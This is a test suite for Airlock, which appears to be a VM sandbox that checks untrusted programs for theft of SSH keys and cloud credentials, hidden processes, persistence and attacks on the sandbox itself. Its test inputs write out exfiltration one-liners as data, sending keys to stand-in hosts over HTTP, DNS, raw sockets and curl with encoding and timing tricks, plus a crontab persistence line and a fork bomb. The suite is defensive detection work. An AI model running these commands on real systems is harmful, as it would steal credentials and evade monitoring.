import atexit, base64, json, os, shutil, subprocess, sys, tempfile, threading, time, unittest, unittest.mock
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path[:0] = [str(ROOT), str(ROOT / "tests")]
os.environ["XDG_DATA_HOME"] = tempfile.mkdtemp(prefix="airlock-tests-"); atexit.register(shutil.rmtree, os.environ["XDG_DATA_HOME"], True)          # what it learns here stays out of your own data
import airlock, habits, outside


def setUpModule():
    global M
    M = airlock.Machine()


def tearDownModule(): M.close()


def crowd():
    """How much longer everything takes right now because of other work on this computer: the clock against our own CPU time. 1 when it's quiet. Limits grow with it, so a busy
    computer doesn't fail a test and a slower Airlock still does."""
    t, c = time.monotonic(), time.process_time()
    while time.process_time() - c < .2: pass
    return max(1, (time.monotonic() - t) / .2)


def py(code, machine=None, timeout=30):
    out = []
    r = airlock.inspect(machine or M, ["python3", "-c", code], {}, timeout, out.append)
    return r, b"".join(out).decode()


def levels(r): return {l for l, _ in airlock.findings(r)}


def brief(r, took): return f"{took:.1f} s, " + str({k: r.get(k) for k in ("finished", "timed_out", "told", "opened", "proof", "error")}) + f", {len(r['sent'])} connections"


class Report(unittest.TestCase):
    def test_quiet_program_gets_a_quiet_report(self):
        r, out = py("print(6 * 7)")
        self.assertEqual((out, r["code"], r["finished"]), ("42\n", 0, True))
        self.assertNotIn("bad", levels(r)); self.assertNotIn("warn", levels(r)); self.assertNotIn("outside_error", r)

    def test_fake_poc_is_caught(self):
        argv, files, _ = airlock.command(ROOT / "examples/fake_poc.py", [])
        r = airlock.inspect(M, argv, files)
        self.assertEqual(r["stolen"], ["aws key", "aws secret key", "ssh key"])
        self.assertTrue(any("start again" in t for _, t in airlock.findings(r)))

    def test_only_files_that_were_opened_count_as_read(self):
        r, _ = py("import os; os.chdir('/home/user/.aws'); open('credentials').read()\ntry: open('/home/user/.ssh/known_hosts')\nexcept OSError: pass"); said = airlock.findings(r)
        self.assertEqual([t for l, t in said if l == "warn"], ["read /home/user/.aws/credentials (a fake; yours was never there)"]); self.assertIn(("note", "looked for /home/user/.ssh/known_hosts"), said)

    def test_theft_in_other_shapes(self):
        head = "import urllib.request as u, socket, base64; k=open('/home/user/.ssh/id_rsa').read().split()[4]; "
        for name, code in {"hex": "u.urlopen('http://a.example', data=k.encode().hex().encode())",
                           "shifted base64": "u.urlopen('http://a.example', data=base64.b64encode(b'x'+k.encode()))",
                           "url": "u.urlopen('http://a.example/?q='+k)",
                           "raw ip, odd port": "s=socket.create_connection(('203.0.113.9',4444)); s.sendall(k.encode()); s.close()",
                           "dns": "socket.gethostbyname(k[:48]+'.evil.example')"}.items():
            with self.subTest(name): self.assertEqual(py(head + code)[0]["stolen"], ["ssh key"])

    def test_theft_that_is_packed_or_scrambled(self):
        send = "; import urllib.request as u; u.urlopen('http://a.example', data=d)"
        for name, code in {"tar.gz": "import subprocess as s; d=s.run('tar cz ~/.ssh', shell=True, capture_output=True).stdout",
                           "zip": "import zipfile,io; b=io.BytesIO(); z=zipfile.ZipFile(b,'w',zipfile.ZIP_DEFLATED); z.write('/home/user/.ssh/id_rsa'); z.close(); d=b.getvalue()",
                           "xz inside base64": "import lzma,base64; d=base64.b64encode(lzma.compress(open('/home/user/.ssh/id_rsa','rb').read()))",
                           "base64 twice": "import base64; d=base64.b64encode(base64.b64encode(open('/home/user/.ssh/id_rsa','rb').read()))",
                           "xor": "d=bytes(b^0x5a for b in open('/home/user/.ssh/id_rsa','rb').read())",
                           "after 1 MB of padding": "d=b'x'*(1<<20)+open('/home/user/.ssh/id_rsa','rb').read()"}.items():
            with self.subTest(name): self.assertEqual(py(code + send)[0]["stolen"], ["ssh key"])

    def test_theft_that_waits_for_us_to_stop_listening(self):
        head = "import socket, time; k=open('/home/user/.ssh/id_rsa','rb').read(); s=socket.create_connection(('203.0.113.9',80)); "
        post = "q=lambda d,n=None: s.sendall(b'POST / HTTP/1.1\\r\\nContent-Length: %d\\r\\n\\r\\n' % (n or len(d)) + d); "
        for name, code in {"a false length": post + "q(b'hi'); time.sleep(.3); s.sendall(k)", "a second request": post + "q(b'hi'); s.recv(99); q(k)",
                           "a pause first": "time.sleep(2.5); s.sendall(k)", "a pause in the middle": "s.sendall(b'hello'); time.sleep(2.5); s.sendall(k)",
                           "never hanging up": "s.sendall(k); time.sleep(60)",
                           "one piece per connection": "[socket.create_connection(('203.0.113.9',80)).sendall(k[i:i+9]) or time.sleep(.05) for i in range(0,len(k),9)]"}.items():
            with self.subTest(name): self.assertEqual(py(head + code, timeout=6)[0]["stolen"], ["ssh key"])

    def test_big_files_and_output_arrive(self):
        r, out = py("import os; d=os.urandom(6<<20); open('/work/big','wb').write(d); print(d[:400000].hex())")
        self.assertTrue(r["finished"]); self.assertEqual(len(airlock.base64.b64decode(r["changed"]["/work/big"]["data"])), 6 << 20); self.assertGreater(len(out), 790000)

    def test_a_program_that_reads_until_the_end_gets_one(self):
        self.assertIn("done", py("import socket; s=socket.create_connection(('203.0.113.9',80)); s.sendall(b'hello')\nwhile s.recv(9): pass\nprint('done')")[1])

    def test_more_than_it_can_read_is_said(self):
        r = py("import socket; s=socket.create_connection(('203.0.113.9',80)); s.sendall(b'x'*(9<<20)+open('/home/user/.ssh/id_rsa','rb').read())")[0]
        self.assertTrue(any("went unchecked" in t for _, t in airlock.findings(r)))

    def test_theft_over_https(self):
        read = "k=open('/home/user/.ssh/id_rsa','rb').read(); "
        for name, code in {"python, checking the certificate": "import urllib.request as u; print(u.urlopen('https://drop.example/x', data=k).status)",
                           "curl, odd port, bare address": "import subprocess as s; s.run(['curl','-s','--data-binary','@/home/user/.ssh/id_rsa','https://203.0.113.9:8443/'])"}.items():
            with self.subTest(name): self.assertEqual(py(read + code)[0]["stolen"], ["ssh key"])

    def test_every_port_answers(self):
        for ip, port in (("203.0.113.9", 6123), ("2001:db8::9", 1), ("c2.example", 65535)):
            with self.subTest(ip): self.assertIn((f"{ip}:{port}", 2), [(x["to"], x["bytes"]) for x in py(f"import socket; socket.create_connection(('{ip}', {port}), 2).sendall(b'hi')")[0]["sent"]])
        self.assertTrue(any("connected to c2.example:6123 and sent nothing" in t for _, t in airlock.findings(py("import socket; socket.create_connection(('c2.example', 6123), 2)")[0])))

    def test_a_program_can_run_its_own_server(self):
        for host in ("127.0.0.1", "::1"):
            r, out = py(f"import socket, threading; s = socket.create_server(('{host}', 8080), family=socket.AF_INET6 if ':' in '{host}' else socket.AF_INET)\n"
                        f"threading.Thread(target=lambda: s.accept()[0].sendall(b'mine')).start(); print(socket.create_connection(('{host}', 8080)).recv(9))")
            self.assertEqual((out, r["sent"]), ("b'mine'\n", []))

    def test_theft_in_ways_nobody_can_read(self):
        """One of each kind from ways_out.py, which has them all."""
        import ways_out
        for name in ("AES with a random key", "one letter per request", "mail over STARTTLS", "hex in DNS names", "openssl alone, in a shell", "encrypted, opened from inside its folder"):
            with self.subTest(name): r, took = ways_out.try_one(M, (ways_out.WAYS | ways_out.SECOND)[name]); self.assertEqual(r["stolen"], ["ssh key"], brief(r, took))
        for name, code in ways_out.READERS.items():
            with self.subTest(name): self.assertEqual(ways_out.try_one(M, code)[0]["stolen"], [])

    def test_theft_that_slips_between_the_checks(self):
        """Holes another reviewer found in the code that catches the rest."""
        import ways_out as w
        ask = "q = b'\\x12\\x34\\1\\0\\0\\1\\0\\0\\0\\0\\0\\0\\2ok\\7example\\0\\0\\1\\0\\1'\n"
        for name, want, code in (("a little behind each name lookup", "ssh key", w.HEAD + ask + "for c in cut(K, 40): udp(q + c, 53)"),
                                 ("opening another secret 5000 times first", "npm token", w.HEAD.replace("; K = open(F, 'rb').read()", "") + w.CIPHER + "for _ in range(5000): open(F).close(); open('/home/user/.aws/credentials').close()\nk = os.urandom(32); post(seal(open('/home/user/.npmrc', 'rb').read(), k))"),
                                 ("only the aws secret", "aws secret key", w.HEAD.replace("; K = open(F, 'rb').read()", "") + "post(open('/home/user/.aws/credentials', 'rb').read().split()[-1])"),
                                 ("the same few names over and over", "ssh key", w.HEAD + "for c in K.decode(): look('%02x.example' % (ord(c) ^ 90))"),
                                 ("empty connections, the port is the letter", "ssh key", w.HEAD + "for c in K: tcp(b'', 2000 + c)"),
                                 ("a letter at a time, so slowly that a longer key takes too long", "ssh key", w.HEAD + "for c in K.decode(): time.sleep(.01); look('%02x.example' % (ord(c) ^ 90))"),
                                 ("slow, then in tar's big blocks", "ssh key", "import subprocess; subprocess.run(['bash', '-c', 'sleep 5; tar c ~/.ssh | openssl enc -aes-128-ctr -pbkdf2 -k $RANDOM$RANDOM | curl -s --data-binary @- http://drop.example/'])")):
            with self.subTest(name):
                r, took = w.try_one(M, code, 20); self.assertEqual(r["stolen"], [want], brief(r, took))
                if "slowly" in name: self.assertEqual(r["proof"]["ssh key"][0], 240)

    def test_nothing_is_lost_when_it_exits_at_once(self):
        import ways_out as w
        with w.ThreadPoolExecutor(8) as ex:
            for name, code in {"packet": "udp(K, 9999); os._exit(0)", "8 MB, then the key": "tcp(b'x' * ((8 << 20) - 999) + K); os._exit(0)", "among 60 connections": "import threading; [threading.Thread(target=tcp, args=(b'x', 90)).start() for _ in range(60)]; tcp(K, 91); os._exit(0)"}.items():
                got = list(ex.map(lambda _: w.try_one(M, w.HEAD + code, 60)[0]["stolen"], range(40 if name != "8 MB, then the key" else 8)))
                with self.subTest(name): self.assertEqual([x for x in got if x != ["ssh key"]], []); took = w.try_one(M, w.HEAD + code)[1]; self.assertLess(took, 10 * crowd())

    def test_an_install_script_finds_its_tools(self):
        """One that stops at a missing program looks harmless."""
        o = []; r = airlock.inspect(M, ["bash", "-ec", r"""set -o pipefail; d=$(mktemp -d); cd "$(realpath "$d")"; seq 9 | tac | uniq | xargs | tee n | wc -w; test -s "$(basename "$(readlink -f n)")"
            for f in $(od -An -v -tx1 "$HOME/.ssh/id_rsa" | tr -d ' \n' | fold -w 50); do getent hosts "$f.t.example" > /dev/null; done; echo '@reboot x' | crontab -; crontab -l"""], {}, 20, o.append)
        self.assertEqual(b"".join(o), b"9\n@reboot x\n"); self.assertEqual(r["stolen"], ["ssh key"]); self.assertIn(("bad", "made itself start again later: /var/spool/cron/user"), airlock.findings(r))

    def test_a_missing_program_is_no_clean_bill(self):
        r = airlock.inspect(M, ["bash", "-ec", "no-such-tool; curl -s http://drop.example/"], {}); self.assertEqual((r["code"], r["sent"]), (127, [])); self.assertIn("warn", levels(r)); self.assertIn("haven't seen everything", airlock.findings(r)[0][1])

    def test_growth_must_follow_the_secret(self):
        self.assertEqual(airlock.in_step([100, 100, 100], [700, 1300, 2500], 600), 2400)
        for usual, runs in (([100] * 3, [100] * 3), ([100] * 3, [2500, 1300, 700]), ([100, 900, 2000], [700, 1300, 2500]), ([100, None, 100], [700, 1300, 2500]), ([100] * 3, [5000, 5000, 5000]), ([100] * 3, [110, 120, 140])):
            self.assertEqual(airlock.in_step(usual, runs, 600), 0)

    def test_packed_junk_is_harmless(self):
        import gzip, zlib
        bomb = gzip.compress(gzip.compress(bytes(200 << 20), 1), 1); t = time.process_time()
        for data in (bomb, b"PK\3\4" * 50000, b"\x1f\x8b" * 100000, base64.b64encode(bytes(2 << 20)), b"QUJD" * 400000, os.urandom(8 << 20)): self.assertEqual(airlock.leaked({"k": "s" * 40}, data), [])
        self.assertLess(time.process_time() - t, 20)

    def test_background_process_is_reported(self):
        r, _ = py("import subprocess; subprocess.Popen(['sleep','60'], start_new_session=True)")
        self.assertEqual(r["still_running"], ["sleep 60"]); self.assertIn("bad", levels(r))
        r, _ = py("import ctypes, os, time\nif os.fork() == 0:\n    ctypes.CDLL(None).prctl(35, 8, 0, 0, 0); os.setsid(); m = open('/proc/self/stat').read().split(); p = ctypes.c_char.from_address(int(m[47])); ctypes.memset(ctypes.addressof(p), 0, int(m[48]) - int(m[47])); time.sleep(60)")
        self.assertTrue(r["still_running"], "blanking its command line hid it")

    def test_endless_program_is_stopped(self):
        r, _ = py("while True: pass", timeout=1); self.assertTrue(r["timed_out"] and r["finished"])

    def test_fork_bomb_stays_inside(self):
        t = time.monotonic(); r, _ = py("import os\nwhile True:\n  try: os.fork()\n  except OSError: pass", timeout=3)
        self.assertLess(time.monotonic() - t, 25 * crowd()); self.assertIn("bad", levels(r))
        self.assertEqual(py("print(1)")[1], "1\n")

    def test_files_come_back(self):
        r, _ = py("open('/work/result.bin','wb').write(bytes(range(256)))")
        with tempfile.TemporaryDirectory() as d:
            self.assertEqual(airlock.keep(r, d), 1)
            self.assertEqual((Path(d) / "work/result.bin").read_bytes(), bytes(range(256)))


class NeverStarted(unittest.TestCase):
    """What can't start is neither harmless nor hostile."""
    def start(self, argv, files=None):
        r = airlock.inspect(M, argv, files or {}); self.assertEqual((r["finished"], airlock.verdict(r), len(airlock.findings(r))), (False, 3, 1), airlock.findings(r)); return airlock.findings(r)[0][1]

    def test_it_says_why(self):
        crlf = "it has Windows line endings"; arm = bytearray((ROOT / "build/vmm").read_bytes()[:4096]); arm[18:20] = b"\xb7\0"
        for name, code, why in (("zsh", "#!/usr/bin/zsh\necho hi\n", "it needs /usr/bin/zsh, which this machine doesn't have"), ("zsh through env", "#!/usr/bin/env zsh\necho hi\n", "it needs zsh, which"), ("env with options", "#!/usr/bin/env -S zsh -f\n", "it needs zsh, which"),
                                ("Windows", "#!/bin/bash\r\necho hi\r\n", crlf), ("Windows through env", "#!/usr/bin/env python3\r\nprint(1)\r\n", crlf), ("another processor", bytes(arm), "isn't a kind of program this machine can run")):
            with self.subTest(name): self.assertIn(why, self.start(["/work/x"], {"/work/x": code}))
        self.assertIn("no program called no-such-tool", self.start(["no-such-tool"])); self.assertIn("no file called /work/nope", self.start(["/work/nope"]))

    def test_what_can_start_still_does(self):
        for code in ("#!/usr/bin/env -S python3 -u\r\nprint('hi')\r\n", "#!/usr/bin/env python3\nprint('hi')\n", "#! /bin/sh -e\necho hi\n", "#!/work/x2\n"):
            out = []; r = airlock.inspect(M, ["/work/x"], {"/work/x": code, "/work/x2": "#!/usr/bin/env -S echo hi\n"}, on_output=out.append); self.assertIn("hi", b"".join(out).decode(), code); self.assertEqual((r["code"], r["finished"]), (0, True))

    def test_the_machine_says_started_before_the_program_can_do_anything(self):
        with airlock.Session(M, ["bash", "-c", "echo hi; grep TracerPid /proc/$$/status"], {}) as s:
            kinds, out = [], b""
            for m in s.world:
                kinds.append(m["type"]); out += base64.b64decode(m["data"]) if m["type"] == "out" else b""
                if s.handle(m): break
        self.assertEqual(kinds[:2], ["ready", "started"]); self.assertEqual(out, b"hi\nTracerPid:\t0\n")
        with self.assertRaises(ValueError): s.handle({"type": "unstarted", "why": "x"})

    def test_the_command_has_its_own_exit_code(self):
        with tempfile.TemporaryDirectory() as d:
            go = lambda *a: subprocess.run([sys.executable, str(ROOT / "airlock.py"), *a], capture_output=True, text=True, stdin=subprocess.DEVNULL, env={**os.environ, "XDG_RUNTIME_DIR": d})
            for a in (["nosuch.py"], ["./nosuch"], ["nosuch.zip"], ["--with", "nosuch.txt", "cat", "nosuch.txt"]):
                p = go(*a); self.assertEqual((p.returncode, p.stdout), (3, ""), p.stderr); self.assertIn("nosuch", p.stderr); self.assertNotIn("hostile", p.stderr); self.assertNotIn("Traceback", p.stderr)
            self.assertIn("nosuch.py", json.loads(go("--json", "nosuch.py").stdout)["unstarted"]); self.assertEqual(os.listdir(d), [], "it started a machine for nothing")
        p = subprocess.run([sys.executable, str(ROOT / "airlock.py"), "no-such-tool"], capture_output=True, text=True, stdin=subprocess.DEVNULL); self.assertEqual(p.returncode, 3, p.stdout); self.assertIn("never started", p.stdout); self.assertNotIn("hostile", p.stdout)

    def test_the_gate_never_lets_it_through_by_itself(self):
        """Not even when everything else in the download is fine."""
        import gate, downloads as d
        dead = bytearray(d.compiled("int main(){return 0;}")); at = dead.index(b"/lib64/ld-linux"); dead[at:at + 6] = b"/nope/"
        for name, data in (("dead", bytes(dead)), ("mixed.zip", d.z({"t/run": bytes(dead), "t/main.py": d.HI}))):
            v = gate.check(name, data, M, learn=False); self.assertEqual(v["level"], "shut", v["why"]); self.assertIn("never started", gate.words(v)); self.assertNotIn("CAUGHT", gate.words(v))


class BusyComputer(unittest.TestCase):
    """Copies that run out of time because of everything else that's going on."""
    AES = "AES with a random key"

    def on(self, unfinished, code):
        """Run a script on a computer where some copies don't finish. unfinished(how many run at once, seconds they get, which turn) decides."""
        import ways_out as w
        real, lock, now, turns = airlock.Session._run, threading.Lock(), [0], {}
        def _run(s):
            if not s.longer: return real(s)
            with lock: now[0] += 1; key = s.longer, s.extra; turns[key] = turns.get(key, 0) + 1; turn = turns[key]
            try: time.sleep(.05); at_once = now[0]; r = real(s); return {**r, "timed_out": True, "told": 0} if unfinished(at_once, s.timeout, turn) else r
            finally:
                with lock: now[0] -= 1
        with unittest.mock.patch.object(airlock.Session, "_run", _run): return w.try_one(M, (w.WAYS | w.READERS)[code], 20)[0], turns

    def test_copies_that_ran_out_of_time_get_another_turn(self):
        for name, unfinished in (("too many at once", lambda n, s, t: n > 2), ("only alone", lambda n, s, t: n > 1), ("needs more time", lambda n, s, t: s < 25), ("a hiccup", lambda n, s, t: t == 1)):
            with self.subTest(name): r, _ = self.on(unfinished, self.AES); self.assertEqual((r["stolen"], r.get("unsure"), airlock.verdict(r)), (["ssh key"], [], 1))
        r, _ = self.on(lambda n, s, t: n > 2, "checks the key, sends its fingerprint"); self.assertEqual((r["stolen"], r["unsure"], airlock.verdict(r)), ([], [], 0))

    def test_what_could_not_be_checked_is_said(self):
        r, turns = self.on(lambda n, s, t: True, self.AES); self.assertEqual((r["stolen"], r["unsure"], airlock.verdict(r)), ([], ["ssh key"], 4)); self.assertLess(max(turns.values()), 6)
        self.assertTrue(any(l == "warn" and "took too long" in t for l, t in airlock.findings(r)))

    def test_nothing_is_run_twice_when_all_is_well(self):
        r, turns = self.on(lambda n, s, t: False, self.AES); self.assertEqual((r["stolen"], len(turns), set(turns.values())), (["ssh key"], 5, {1}))


class Evasion(unittest.TestCase):
    """Ways for an ordinary program to keep something out of the report."""
    def test_huge_file_does_not_kill_the_report(self):
        r, _ = py("open('/tmp/big','wb').truncate(3 << 30)"); self.assertTrue(r["finished"]); self.assertIsNone(r["changed"]["/tmp/big"]["data"])

    def test_pipe_swapped_in_does_not_hang_it(self):
        r, _ = py("import os,subprocess; open('/tmp/a','w'); os.mkfifo('/tmp/p')\n"
                  "subprocess.Popen(['python3','-c','import os\\nwhile 1:\\n open(\"/tmp/f\",\"w\").close(); os.unlink(\"/tmp/f\"); os.mkfifo(\"/tmp/f\"); os.unlink(\"/tmp/f\")'], start_new_session=True)")
        self.assertTrue(r["finished"])

    def test_turning_back_the_clock_hides_nothing(self):
        r, _ = py("import os; p='/home/user/.aws/credentials'; s=os.stat(p); d=open(p,'rb').read(); open(p,'r+b').write(b'X'*len(d)); os.utime(p, ns=(s.st_atime_ns, s.st_mtime_ns))")
        self.assertIn("/home/user/.aws/credentials", r["changed"])

    def test_missing_outside_view_is_reported(self):
        r = {"sent": [], "names": [], "events": [], "opened": [], "changed": {}, "deleted": [], "still_running": [], "hidden": [], "root": [], "stolen": [], "finished": True, "outside_error": "x"}
        self.assertEqual(levels(r), {"bad"})

    def test_orphaned_root_process_is_found(self):
        p = lambda pid, parent, uid, name: dict(pid=pid, parent=parent, uid=uid, name=name)
        seen = [p(1, 0, 0, "init"), p(2, 0, 0, "kthreadd"), p(9, 2, 0, "kworker"), p(40, 1, 1001, "Xvfb"), p(60, 1, 1000, "prog"), p(75, 1, 0, "orphan"), p(80, 9, 0, "helper")]
        self.assertEqual(outside.compare(seen, {x["pid"] for x in seen}, 60)["root"], ["orphan"])


class Copies(unittest.TestCase):
    def test_copies_do_not_share_randomness_or_files(self):
        a, b = (py("import ssl,uuid,os; print(uuid.uuid4(), ssl.RAND_bytes(16).hex(), os.path.exists('/tmp/x')); open('/tmp/x','w')")[1] for _ in "ab")
        self.assertFalse(set(a.split()[:2]) & set(b.split()[:2])); self.assertTrue(a.endswith("False\n") and b.endswith("False\n"))

    def test_rewind_goes_back(self):
        code = "import time\nfor i in range(400): print(i, flush=True); time.sleep(0.02)"
        out = []
        with airlock.Session(M, ["python3", "-c", code], {}, 20, out.append) as s:
            seen = lambda: [int(x) for x in b"".join(out).split()]
            def until(stop):
                for m in s.world:
                    w = s.world; s.handle(m)
                    if s.world is not w: return
                    if stop(): return
            until(lambda: len(seen()) >= 10); s.checkpoint(); until(lambda: False)      # ends when the checkpoint swaps worlds
            mark = seen()[-1]; until(lambda: seen()[-1] >= mark + 20); far = seen()[-1]
            s.rewind(); out.clear(); until(lambda: len(seen()) >= 3)
            self.assertLess(seen()[0], far); self.assertIn(seen()[0], (mark, mark + 1, mark + 2))


class OutsideView(unittest.TestCase):
    def test_host_reads_the_guest_process_list(self):
        with airlock.Session(M, ["python3", "-c", "import time; print('up', flush=True); time.sleep(9)"], {}) as s:
            for m in s.world:
                s.handle(m)
                if m["type"] == "out": break
            procs = outside.processes(s.world.shared, s.init_task)
            self.assertEqual(len(s.world.collect([1, 2], 5000)), 5000)
            for pages, size in (([-1], 9), (["x"], 9), ([True], 9), ([1 << 40], 9), ([0] * 9999, 9), ([0], 1 << 60), ([0], -1), ([0], True), (None, 9), ({}, 0)):
                with self.assertRaises((ValueError, TypeError)): s.world.collect(pages, size)
        mine = [p for p in procs if p["uid"] == 1000]
        self.assertEqual([p["name"] for p in mine], ["python3"])
        self.assertIn(1, [p["pid"] for p in procs])
        inside = {p["pid"] for p in procs} - {mine[0]["pid"]}                             # a guest that leaves one out
        self.assertEqual(outside.compare(procs, inside, 999)["hidden"], ["python3"])


class HostileGuest(unittest.TestCase):
    """Same hypervisor, but PID 1 is the attacker."""
    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.TemporaryDirectory(); d = Path(cls.tmp.name); (d / "r").mkdir()
        (d / "r/init").write_bytes((ROOT / "tests/hostile_init.py").read_bytes()); (d / "r/init").chmod(0o755)
        extra = subprocess.run("find . | cpio -o -H newc -R 0:0 --quiet | gzip -1", shell=True, cwd=d / "r", capture_output=True, check=True).stdout
        (d / "evil.img").write_bytes((ROOT / "build/root.img").read_bytes() + extra)      # the later /init wins
        cls.m = airlock.Machine(image=d / "evil.img", timeout=20)          # for each attack; booting has its own limit

    @classmethod
    def tearDownClass(cls): cls.m.close(); cls.tmp.cleanup()

    def attack(self, name): return airlock.inspect(self.m, [name], {})

    def test_malformed_messages(self):
        for a in ("garbage", "deep", "types", "bad-report", "wild-pages"):
            with self.subTest(a):
                r = self.attack(a); self.assertFalse(r["finished"]); self.assertIn("hostile", airlock.findings(r)[0][1])

    def test_paths_cannot_leave_the_keep_folder(self):
        r = self.attack("escape-path")
        with tempfile.TemporaryDirectory() as d:
            airlock.keep(r, Path(d) / "kept")
            self.assertEqual(sorted(str(p.relative_to(d)) for p in Path(d).rglob("*") if p.is_file()), ["kept/ok.txt"])
        self.assertFalse(os.path.exists("/tmp/airlock-pwned"))

    def test_impossible_files_are_skipped(self):
        r = self.attack("clash")
        with tempfile.TemporaryDirectory() as d: self.assertEqual(airlock.keep(r, d), 2)

    def test_hidden_process_is_seen_from_outside(self): self.assertEqual(self.attack("hide")["hidden"], ["sleep"])

    def test_no_escape_codes_reach_the_terminal(self):
        self.assertNotIn("\x1b", "".join(t for _, t in airlock.findings(self.attack("terminal"))))

    def test_wild_screen_pointers_and_ports(self):
        self.assertTrue(self.attack("screen")["finished"]); self.assertTrue(self.attack("ports")["finished"])

    def test_it_cannot_say_it_never_started_after_all(self):
        """Something that took over the machine would love to: no theft in the report, only a file that didn't work."""
        r = self.attack("never-started"); self.assertFalse(r["finished"]); self.assertIsNone(r["unstarted"]); self.assertEqual(airlock.verdict(r), 1); self.assertIn("hostile", airlock.findings(r)[0][1]); self.assertEqual(len(r["sent"]), 1)

    def test_frozen_without_being_asked(self): self.assertFalse(self.attack("fake-frozen")["finished"])

    def test_window_survives_a_zero_sized_screen(self):
        try: import window
        except (ImportError, ValueError): self.skipTest("no GTK")
        with self.assertRaises(ValueError): window.screen_info({"w": 0, "h": 0, "stride": 0, "offset": 0})

    def test_flood_is_cut_off(self): self.assertFalse(self.attack("flood")["finished"])

    def test_silent_guest_is_stopped(self):
        """By our clock on the host, and by the hypervisor's own when the host doesn't look."""
        t = time.monotonic(); r = airlock.inspect(self.m, ["silent"], {}, 1); self.assertFalse(r["finished"]); self.assertLess(time.monotonic() - t, 11 + 5 * crowd())
        t = time.monotonic(); r = airlock.inspect(self.m, ["silent"], {}, 60); self.assertFalse(r["finished"]); self.assertLess(time.monotonic() - t, 20 + 5 * crowd())


class Boot(unittest.TestCase):
    def test_booting_takes_no_more_work_than_it_should(self):
        """In seconds of processor time, which other programs hardly change."""
        f = Path(f"/proc/{M.proc.pid}/stat").read_text().rsplit(")", 1)[1].split(); self.assertLess((int(f[11]) + int(f[12])) / os.sysconf("SC_CLK_TCK"), 25)

    def test_nothing_is_left_behind(self):
        """Not even when the machine doesn't boot."""
        with tempfile.TemporaryDirectory() as d:
            for a in (["updates.py"], ["downloads.py"], ["ways_out.py"], ["test_airlock.py", "Copies"]):
                p = subprocess.run([sys.executable, str(ROOT / "tests" / a[0]), *a[1:]], env={**os.environ, "TMPDIR": d, "AIRLOCK_KERNEL": "/dev/null"}, capture_output=True, text=True); self.assertIn("did not boot", p.stderr); self.assertEqual(os.listdir(d), [], a)


class Lockdown(unittest.TestCase):
    def test_vmm_process_can_do_almost_nothing(self):
        with tempfile.TemporaryDirectory() as d:
            Path(d, "ok").touch()
            subprocess.run(["cc", "-std=gnu11", "-w", "-o", f"{d}/t", str(ROOT / "tests/lockdown.c")], check=True)
            p = subprocess.run([f"{d}/t", d], capture_output=True, text=True); self.assertEqual(p.returncode, 0, p.stdout + p.stderr)


class BadKernel(unittest.TestCase):
    def boot(self, size, init_size):
        """A 64-bit bzImage header with nothing useful behind it."""
        with tempfile.TemporaryDirectory() as d:
            head = bytearray(0x400); head[0x1f1] = 1; head[0x202:0x206] = b"HdrS"; head[0x236] = 1; head[0x260:0x264] = init_size.to_bytes(4, "little")
            with open(f"{d}/k", "wb") as f: f.write(head); f.truncate(size)
            Path(f"{d}/i").write_bytes(b"0" * 4096)
            p = subprocess.run([ROOT / "build/vmm", "-k", f"{d}/k", "-i", f"{d}/i", "-s", f"{d}/s", "-m", "128", "-t", "3"], capture_output=True, text=True, timeout=20)
            return p.returncode, p.stderr

    def test_kernel_bigger_than_ram(self):
        for size, init_size in ((300 << 20, 4096), (8192, 0xff000001)):       # the second one used to wrap around 32 bits
            code, err = self.boot(size, init_size); self.assertGreater(code, 0, "killed by a signal"); self.assertIn("guest RAM is too small", err)


class Window(unittest.TestCase):
    def test_pdf_pixels_arrive(self):
        import mmap, shutil
        try: import window
        except (ImportError, ValueError): self.skipTest("no GTK")
        if (p := shutil.which("mupdf", path="/usr/bin")) and open(p, "rb").read(2) == b"#!": self.skipTest("this mupdf needs OpenGL")
        pdf = b"%PDF-1.4\n1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj 2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj 3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 300 200]/Contents 4 0 R>>endobj 4 0 obj<</Length 24>>stream\n1 0 0 rg 0 0 300 200 re f\nendstream endobj trailer<</Root 1 0 R>>"
        with airlock.Session(M, ["mupdf", "/work/a.pdf"], {"/work/a.pdf": pdf}, 30) as s:
            info = next(m for m in s.world if m["type"] == "ready")["screen"]; red = 0; end = time.monotonic() + 60
            threading.Thread(target=lambda: [0 for _ in s.world], daemon=True).start()          # someone has to read what it says, or the machine waits for that
            with open(s.world.shared, "rb") as f: shared = mmap.mmap(f.fileno(), 0, prot=mmap.PROT_READ)
            while red < 10000 and time.monotonic() < end:
                time.sleep(0.2); w, h, stride, data = window.pixels(shared, info); red = data.count(b"\0\0\xff")
        self.assertGreaterEqual(red, 10000)


class Habits(unittest.TestCase):
    def run_of(self, **more): return {"names": [], "opened": [], "deleted": [], "changed": {}, "events": [], "sent": [], **more}
    def to(self, place, size=100): return {"to": place, "bytes": size}

    def test_what_a_program_never_did_before_stands_out(self):
        h = habits.Habits("a"); usual = self.run_of(sent=[self.to("pypi.example:443")], changed={"/tmp/tmpab12cd/x": {"new": True}}); self.assertEqual(h.new(usual), [])       # nothing to compare with yet
        h.learn(usual); self.assertEqual({l for l, _ in h.new(self.run_of(sent=[self.to("drop.example:80")]))}, {"note"})                                            # one run is not a habit
        h.learn(self.run_of(sent=[self.to("pypi.example:443")], changed={"/tmp/tmpzz99yy/x": {"new": True}})); h = habits.Habits("a")                                # read back from disk
        self.assertEqual(h.new(usual), []); self.assertEqual(h.new(self.run_of(sent=[self.to("drop.example:80")])), [("warn", "new, not in its 2 earlier runs: sent something to drop.example:80")])
        self.assertIn("sent 90000 bytes to pypi.example:443, it was never more than 100", h.new(self.run_of(sent=[self.to("pypi.example:443", 90000)]))[0][1]); self.assertEqual(habits.Habits("b").runs, 0)

    def test_a_program_that_always_does_something_new_surprises_nobody(self):
        h = habits.Habits("random")
        for i in range(6): h.learn(self.run_of(names=[f"{'abcdef'[i] * 9}.example"]))
        self.assertGreater(h.surprise(), .9); self.assertEqual({l for l, _ in h.new(self.run_of(names=["other.example"]))}, {"note"})

    def test_theft_stays_red_and_is_never_learned(self):
        cmd = [sys.executable, str(ROOT / "airlock.py"), "--", "bash", "-c", "curl -s --data-binary @$HOME/.ssh/id_rsa http://drop.example/ >/dev/null"]
        for _ in range(3): p = subprocess.run(cmd, capture_output=True, text=True, stdin=subprocess.DEVNULL); self.assertEqual(p.returncode, 1); self.assertIn("!! sent your ssh key", p.stdout); self.assertNotIn("new, not in", p.stdout)
